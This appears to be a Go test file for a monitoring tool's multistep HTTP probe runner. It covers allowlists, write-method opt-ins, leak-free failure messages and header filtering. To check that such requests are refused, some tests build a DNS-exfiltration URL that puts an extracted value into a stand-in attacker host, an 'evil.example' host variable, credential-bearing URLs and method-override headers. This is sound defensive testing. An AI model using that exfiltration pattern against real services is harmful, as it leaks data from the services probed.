package probe

import (
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"sync/atomic"
	"testing"

	ovpv1 "github.com/tsix2019/omniviewplus/proto/ovp/v1"
)

func newAPIServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("POST /login", func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		if string(body) != `{"user":"u"}` || r.Header.Get("Content-Type") != "application/json" {
			http.Error(w, "bad login", http.StatusBadRequest)
			return
		}
		_, _ = w.Write([]byte(`{"data":{"token":"abc","id":7}}`))
	})
	mux.HandleFunc("GET /items/7", func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer abc" {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		_, _ = w.Write([]byte(`{"status":"ok","count":3}`))
	})
	mux.HandleFunc("GET /health", func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`{"status":"ok","count":3}`))
	})
	mux.HandleFunc("GET /teapot", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusTeapot)
		_, _ = w.Write([]byte(`{}`))
	})
	mux.HandleFunc("GET /away", func(w http.ResponseWriter, r *http.Request) {
		// 10.255.255.1 is never dialled: the allowlist rejects it first.
		http.Redirect(w, r, "http://10.255.255.1/", http.StatusFound)
	})
	mux.HandleFunc("GET /loop", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "/loop", http.StatusFound)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

func loginSteps(base string) []*ovpv1.HttpStep {
	return []*ovpv1.HttpStep{
		{
			Method:  "POST",
			Url:     base + "/login",
			Headers: map[string]string{"Content-Type": "application/json"},
			Body:    `{"user":"u"}`,
			Extract: map[string]string{"token": "data.token", "id": "data.id"},
		},
		{
			Url:        base + "/items/{{id}}",
			Headers:    map[string]string{"Authorization": "Bearer {{ token }}"},
			JsonPath:   "status",
			JsonExpect: "== ok",
		},
	}
}

func multistep(steps []*ovpv1.HttpStep) *ovpv1.ProbeSpec {
	return &ovpv1.ProbeSpec{Id: 1, Kind: "multistep", IntervalSec: 60, TimeoutSec: 5, Steps: steps}
}

// writeRunner is a test runner with the probe_write opt-in on, which the
// login flow (POST with a body) needs.
func writeRunner(allow Allowlist) *Runner {
	r := newTestRunner(allow)
	r.AllowWrite = true
	return r
}

func TestMultistepPassesVariablesBetweenSteps(t *testing.T) {
	srv := newAPIServer(t)
	res := writeRunner(loopbackOnly).Run(context.Background(), multistep(loginSteps(srv.URL)))
	if !res.OK {
		t.Fatalf("Run() = %+v, want OK", res)
	}
}

func TestMultistepFailures(t *testing.T) {
	srv := newAPIServer(t)
	failing := loginSteps(srv.URL)
	failing[1].JsonExpect = "== down"
	undefined := loginSteps(srv.URL)
	undefined[1].Url = srv.URL + "/items/{{nope}}"
	nine := make([]*ovpv1.HttpStep, 9)
	for i := range nine {
		nine[i] = &ovpv1.HttpStep{Url: srv.URL + "/health"}
	}
	tests := []struct {
		name   string
		steps  []*ovpv1.HttpStep
		detail string
	}{
		{"condition in second step", failing, "step 2: json condition failed: status == down (got a string) (status 200, 25 bytes)"},
		{"undefined variable", undefined, "step 2: undefined variable {{nope}}"},
		{"unexpected status", []*ovpv1.HttpStep{{Url: srv.URL + "/teapot"}}, "step 1: status 418 (2 bytes)"},
		{"status mismatch", []*ovpv1.HttpStep{{Url: srv.URL + "/health", ExpectStatus: 204}}, "step 1: status 200, want 204 (25 bytes)"},
		{"keyword missing", []*ovpv1.HttpStep{{Url: srv.URL + "/health", Expect: "nope"}}, "step 1: keyword not found (status 200, 25 bytes)"},
		{"bad extract", []*ovpv1.HttpStep{{Url: srv.URL + "/health", Extract: map[string]string{"x": "missing"}}}, "step 1: extract x: json path missing not found"},
		{"bad method", []*ovpv1.HttpStep{{Method: "PATCH", Url: srv.URL + "/health"}}, "step 1: unsupported method PATCH"},
		{"bad url", []*ovpv1.HttpStep{{Url: "ftp://127.0.0.1/"}}, "step 1: invalid url"},
		{"redirect loop", []*ovpv1.HttpStep{{Url: srv.URL + "/loop"}}, "stopped after 5 redirects"},
		{"no steps", nil, "multistep: needs 1-8 steps"},
		{"too many steps", nine, "multistep: needs 1-8 steps"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			res := writeRunner(loopbackOnly).Run(context.Background(), multistep(tt.steps))
			if res.OK || !strings.Contains(res.Detail, tt.detail) {
				t.Fatalf("Run() = %+v, want failure containing %q", res, tt.detail)
			}
		})
	}
}

func TestMultistepBlockedByAllowlist(t *testing.T) {
	srv := newAPIServer(t)
	res := writeRunner(denyEverything).Run(context.Background(), multistep(loginSteps(srv.URL)))
	if res.OK || res.Detail != "blocked by agent allowlist" {
		t.Fatalf("Run() = %+v, want the agent allowlist message", res)
	}

	hub := writeRunner(denyEverything)
	hub.BlockedDetail = "blocked by hub allowlist"
	res = hub.Run(context.Background(), multistep(loginSteps(srv.URL)))
	if res.OK || res.Detail != "blocked by hub allowlist" {
		t.Fatalf("Run() = %+v, want the hub allowlist message", res)
	}
}

// A redirect must not be a way around the allowlist: the first hop is allowed,
// the redirect target is not.
func TestRedirectTargetIsCheckedAgainstAllowlist(t *testing.T) {
	srv := newAPIServer(t)
	res := newTestRunner(loopbackOnly).Run(context.Background(), multistep([]*ovpv1.HttpStep{{Url: srv.URL + "/away"}}))
	if res.OK || res.Detail != "blocked by agent allowlist" {
		t.Fatalf("Run() = %+v, want blocked", res)
	}
}

func TestHTTPJSONCondition(t *testing.T) {
	srv := newAPIServer(t)
	spec := func(path, expect string) *ovpv1.ProbeSpec {
		return &ovpv1.ProbeSpec{Id: 1, Kind: "http", Target: srv.URL + "/health", IntervalSec: 60, TimeoutSec: 5,
			JsonPath: path, JsonExpect: expect}
	}
	if res := newTestRunner(loopbackOnly).Run(context.Background(), spec("count", "> 2")); !res.OK {
		t.Fatalf("count > 2: %+v, want OK", res)
	}
	res := newTestRunner(loopbackOnly).Run(context.Background(), spec("count", "> 5"))
	if res.OK || res.Detail != "http: json condition failed: count > 5 (got a number) (status 200, 25 bytes)" {
		t.Fatalf("count > 5: %+v, want a failed condition", res)
	}
	withKeyword := spec("status", "== ok")
	withKeyword.Expect = "nope"
	if res := newTestRunner(loopbackOnly).Run(context.Background(), withKeyword); res.OK || !strings.Contains(res.Detail, "keyword not found") {
		t.Fatalf("keyword: %+v, want keyword failure", res)
	}
	if res := newTestRunner(denyEverything).Run(context.Background(), spec("count", "> 2")); res.OK || res.Detail != "blocked by agent allowlist" {
		t.Fatalf("blocked: %+v", res)
	}
}

func TestSubstitute(t *testing.T) {
	vars := map[string]string{"a": "1", "b_2": "two"}
	got, err := substitute("x={{a}}&y={{ b_2 }}&z={{a}}", vars)
	if err != nil || got != "x=1&y=two&z=1" {
		t.Fatalf("substitute() = %q, %v", got, err)
	}
	if got, err := substitute("no variables {here}", vars); err != nil || got != "no variables {here}" {
		t.Fatalf("substitute() = %q, %v", got, err)
	}
	if _, err := substitute("{{missing}}", vars); err == nil || err.Error() != "undefined variable {{missing}}" {
		t.Fatalf("substitute() error = %v", err)
	}
}

// countingServer answers 200 with a JSON body to everything and counts the
// requests by method.
func countingServer(t *testing.T) (*httptest.Server, *atomic.Int64, *atomic.Int64) {
	t.Helper()
	var reads, writes atomic.Int64
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodGet || r.Method == http.MethodHead {
			reads.Add(1)
		} else {
			writes.Add(1)
		}
		_, _ = w.Write([]byte(`{"status":"ok"}`))
	}))
	t.Cleanup(srv.Close)
	return srv, &reads, &writes
}

// D7: without the agent's probe_write opt-in a multistep probe may only send
// GET and HEAD requests without a body. A probe with a refused step is
// refused as a whole, before its first request.
func TestMultistepRefusesWritesWithoutOptIn(t *testing.T) {
	srv, reads, writes := countingServer(t)
	tests := []struct {
		name   string
		steps  []*ovpv1.HttpStep
		detail string
	}{
		{"post", []*ovpv1.HttpStep{{Url: srv.URL + "/a"}, {Method: "POST", Url: srv.URL + "/b"}},
			"step 2: blocked by agent: method POST not allowed (probe_write is off)"},
		{"put", []*ovpv1.HttpStep{{Method: "put", Url: srv.URL + "/a"}},
			"step 1: blocked by agent: method PUT not allowed (probe_write is off)"},
		{"delete", []*ovpv1.HttpStep{{Method: "DELETE", Url: srv.URL + "/a"}},
			"step 1: blocked by agent: method DELETE not allowed (probe_write is off)"},
		{"get with a body", []*ovpv1.HttpStep{{Url: srv.URL + "/a", Body: "x"}},
			"step 1: blocked by agent: request body not allowed (probe_write is off)"},
		{"login flow", loginSteps(srv.URL),
			"step 1: blocked by agent: method POST not allowed (probe_write is off)"},
		// D11: no variables without the opt-in, so a GET cannot carry a
		// value read from one service to another.
		{"extract", []*ovpv1.HttpStep{{Url: srv.URL + "/a", Extract: map[string]string{"t": "status"}}},
			"step 1: blocked by agent: variables not allowed (probe_write is off)"},
		{"variable in the path", []*ovpv1.HttpStep{{Url: srv.URL + "/a"}, {Url: srv.URL + "/{{t}}"}},
			"step 2: blocked by agent: variables not allowed (probe_write is off)"},
		{"variable in a header", []*ovpv1.HttpStep{{Url: srv.URL + "/a", Headers: map[string]string{"X-T": "{{ t }}"}}},
			"step 1: blocked by agent: variables not allowed (probe_write is off)"},
		// D13 and D10 hold with or without the opt-in.
		{"variable in the host", []*ovpv1.HttpStep{{Url: "http://{{t}}.attacker.example/"}},
			"step 1: invalid url: variables are not allowed in the scheme or host"},
		{"credentials", []*ovpv1.HttpStep{{Url: strings.Replace(srv.URL, "http://", "http://u:p@", 1) + "/a"}},
			"step 1: invalid url: credentials are not allowed in the url"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			res := newTestRunner(loopbackOnly).Run(context.Background(), multistep(tt.steps))
			if res.OK || res.Detail != tt.detail {
				t.Fatalf("Run() = %+v, want detail %q", res, tt.detail)
			}
		})
	}
	if n, m := reads.Load(), writes.Load(); n != 0 || m != 0 {
		t.Fatalf("server saw %d reads and %d writes, want none: refused probes must send nothing", n, m)
	}

	// GET and HEAD without a body need no opt-in.
	res := newTestRunner(loopbackOnly).Run(context.Background(), multistep([]*ovpv1.HttpStep{
		{Url: srv.URL + "/a", JsonPath: "status", JsonExpect: "== ok"},
		{Method: "HEAD", Url: srv.URL + "/b"},
	}))
	if !res.OK || reads.Load() != 2 || writes.Load() != 0 {
		t.Fatalf("read-only probe: %+v, reads %d, writes %d; want OK with 2 reads", res, reads.Load(), writes.Load())
	}
}

func TestMultistepWriteOptInAllowsWrites(t *testing.T) {
	srv, _, writes := countingServer(t)
	steps := []*ovpv1.HttpStep{
		{Method: "POST", Url: srv.URL + "/a", Body: `{"x":1}`},
		{Method: "PUT", Url: srv.URL + "/b", Body: "y"},
		{Method: "DELETE", Url: srv.URL + "/c"},
	}
	if res := writeRunner(loopbackOnly).Run(context.Background(), multistep(steps)); !res.OK {
		t.Fatalf("Run() = %+v, want OK with probe_write on", res)
	}
	if writes.Load() != 3 {
		t.Fatalf("server saw %d write requests, want 3", writes.Load())
	}
}

// D7: a failure detail reports the status, the size and the expectation that
// did not hold, never anything the probed service sent: no body text, no
// extracted value, no redirect target.
func TestFailureDetailsCarryNoResponseContent(t *testing.T) {
	const secret = "s3cr3t"
	mux := http.NewServeMux()
	mux.HandleFunc("GET /doc", func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`{"token":"` + secret + `","n":"` + secret + `"}`))
	})
	mux.HandleFunc("GET /err", func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, secret, http.StatusInternalServerError)
	})
	mux.HandleFunc("GET /redirect", func(w http.ResponseWriter, r *http.Request) {
		// A closed loopback port: allowed, so the dial error is what comes back.
		http.Redirect(w, r, "http://127.0.0.1:1/"+secret, http.StatusFound)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)

	tests := []struct {
		name  string
		steps []*ovpv1.HttpStep
	}{
		{"json condition", []*ovpv1.HttpStep{{Url: srv.URL + "/doc", JsonPath: "token", JsonExpect: "== other"}}},
		{"keyword", []*ovpv1.HttpStep{{Url: srv.URL + "/doc", Expect: "absent"}}},
		{"error status", []*ovpv1.HttpStep{{Url: srv.URL + "/err"}}},
		{"status mismatch", []*ovpv1.HttpStep{{Url: srv.URL + "/doc", ExpectStatus: 204}}},
		{"extracted value in a failing url", []*ovpv1.HttpStep{
			{Url: srv.URL + "/doc", Extract: map[string]string{"t": "token"}},
			{Url: "http://127.0.0.1:1/{{t}}"},
		}},
		{"redirect target", []*ovpv1.HttpStep{{Url: srv.URL + "/redirect"}}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			res := writeRunner(loopbackOnly).Run(context.Background(), multistep(tt.steps))
			if res.OK || res.Detail == "" {
				t.Fatalf("Run() = %+v, want a failure", res)
			}
			if strings.Contains(res.Detail, secret) {
				t.Fatalf("detail %q quotes the response", res.Detail)
			}
		})
	}

	spec := &ovpv1.ProbeSpec{Id: 1, Kind: "http", Target: srv.URL + "/doc", IntervalSec: 60, TimeoutSec: 5,
		JsonPath: "n", JsonExpect: "contains zzz"}
	if res := newTestRunner(loopbackOnly).Run(context.Background(), spec); res.OK || strings.Contains(res.Detail, secret) {
		t.Fatalf("http json probe: %+v, want a failure without the response", res)
	}
}

// countingResolver counts lookups and resolves every name to loopback.
type countingResolver struct{ n atomic.Int64 }

func (c *countingResolver) LookupNetIP(context.Context, string, string) ([]netip.Addr, error) {
	c.n.Add(1)
	return []netip.Addr{netip.MustParseAddr("127.0.0.1")}, nil
}

// D13: a value read in one step must never become a host name to look up
// (DNS exfiltration), with or without probe_write. The probe is refused
// before its first request and before any lookup.
func TestDNSRelayIsRefusedBeforeAnyLookup(t *testing.T) {
	srv, reads, writes := countingServer(t)
	steps := []*ovpv1.HttpStep{
		{Url: srv.URL + "/a", Extract: map[string]string{"t": "status"}},
		{Url: "http://{{t}}.attacker.example/"},
	}
	for _, write := range []bool{false, true} {
		res := &countingResolver{}
		r := newTestRunner(allowFunc(func(string, string) bool { return true }))
		r.Resolver = res
		r.AllowWrite = write
		got := r.Run(context.Background(), multistep(steps))
		if got.OK || !strings.HasPrefix(got.Detail, "step ") || !strings.Contains(got.Detail, "not allowed") {
			t.Fatalf("probe_write=%v: Run() = %+v, want a refusal", write, got)
		}
		if res.n.Load() != 0 {
			t.Fatalf("probe_write=%v: %d DNS lookups, want none", write, res.n.Load())
		}
	}
	if reads.Load() != 0 || writes.Load() != 0 {
		t.Fatalf("server saw %d reads, %d writes; want none", reads.Load(), writes.Load())
	}
}

// D12: the hub runner names itself in the refusal.
func TestWriteRefusalNamesTheRunner(t *testing.T) {
	r := newTestRunner(loopbackOnly)
	r.BlockedBy = "hub"
	res := r.Run(context.Background(), multistep([]*ovpv1.HttpStep{{Method: "POST", Url: "http://127.0.0.1/"}}))
	if res.Detail != "step 1: blocked by hub: method POST not allowed (probe_write is off)" {
		t.Fatalf("Run() = %+v", res)
	}
}

func TestStepTarget(t *testing.T) {
	vars := map[string]string{"id": "7", "h": "evil.example", "u": "x:y"}
	if got, err := stepTarget("http://h.test/items/{{id}}?q={{id}}", vars); err != nil || got != "http://h.test/items/7?q=7" {
		t.Fatalf("stepTarget() = %q, %v", got, err)
	}
	for _, raw := range []string{"http://{{h}}/", "http://{{u}}@h.test/", "http://u:p@h.test/", "ftp://h.test/", "{{h}}"} {
		if got, err := stepTarget(raw, vars); err == nil {
			t.Errorf("stepTarget(%q) = %q, want an error", raw, got)
		}
	}
	if got, err := stepTarget("http://h.test/{{x}}", nil); err != nil || got != "http://h.test/{{x}}" {
		t.Errorf("without variables the url is used as written: %q, %v", got, err)
	}
}

type dnsFailResolver struct{}

func (dnsFailResolver) LookupNetIP(_ context.Context, _, host string) ([]netip.Addr, error) {
	return nil, &net.DNSError{Err: "no such host", Name: host, IsNotFound: true}
}

// A failed lookup does not echo the host name, which a redirect may have
// taken from a response.
func TestDNSFailureDetailNamesNoHost(t *testing.T) {
	r := writeRunner(allowFunc(func(string, string) bool { return true }))
	r.Resolver = dnsFailResolver{}
	res := r.Run(context.Background(), multistep([]*ovpv1.HttpStep{{Url: "http://secret-name.test/"}}))
	if res.OK || res.Detail != "step 1: dns lookup failed" {
		t.Fatalf("Run() = %+v, want the fixed dns text", res)
	}
}

// Like the phase-1 http probe, a step tries every allowed address of a host
// name in turn: an unreachable first address does not fail the probe.
func TestStepTriesEveryAllowedAddress(t *testing.T) {
	srv := newAPIServer(t)
	_, port, err := net.SplitHostPort(strings.TrimPrefix(srv.URL, "http://"))
	if err != nil {
		t.Fatal(err)
	}
	// Nothing listens on [::1]:port (or IPv6 is off): the first dial fails.
	r := newTestRunner(loopbackOnly)
	r.Resolver = staticResolver{"::1", "203.0.113.7", "127.0.0.1"}
	res := r.Run(context.Background(), multistep([]*ovpv1.HttpStep{{Url: "http://svc.test:" + port + "/health"}}))
	if !res.OK {
		t.Fatalf("Run() = %+v, want OK through the second allowed address", res)
	}
}

// Headers that change how the request is framed, routed or which method it
// really is are refused, at run time as in validation.
func TestStepRefusesHopAndOverrideHeaders(t *testing.T) {
	srv, reads, _ := countingServer(t)
	for _, h := range []string{"Host", "transfer-encoding", "Proxy-Connection", "X-Method-Override"} {
		res := writeRunner(loopbackOnly).Run(context.Background(), multistep([]*ovpv1.HttpStep{
			{Url: srv.URL + "/a", Headers: map[string]string{h: "x"}},
		}))
		if res.OK || res.Detail != "step 1: header "+h+" not allowed" {
			t.Errorf("header %s: Run() = %+v", h, res)
		}
	}
	if reads.Load() != 0 {
		t.Fatalf("server saw %d requests, want none", reads.Load())
	}
}

// Without a keyword, JSON condition or extract the body is not read: a bad
// status fails the step at once, as in the phase-1 http probe.
func TestStatusIsCheckedBeforeTheBody(t *testing.T) {
	release := make(chan struct{})
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusInternalServerError)
		w.(http.Flusher).Flush()
		<-release // the body never ends while the test runs
	}))
	t.Cleanup(srv.Close)
	t.Cleanup(func() { close(release) })

	spec := multistep([]*ovpv1.HttpStep{{Url: srv.URL + "/"}})
	spec.TimeoutSec = 10
	res := newTestRunner(loopbackOnly).Run(context.Background(), spec)
	if res.OK || res.Detail != "step 1: status 500" {
		t.Fatalf("Run() = %+v, want an immediate status failure", res)
	}
}
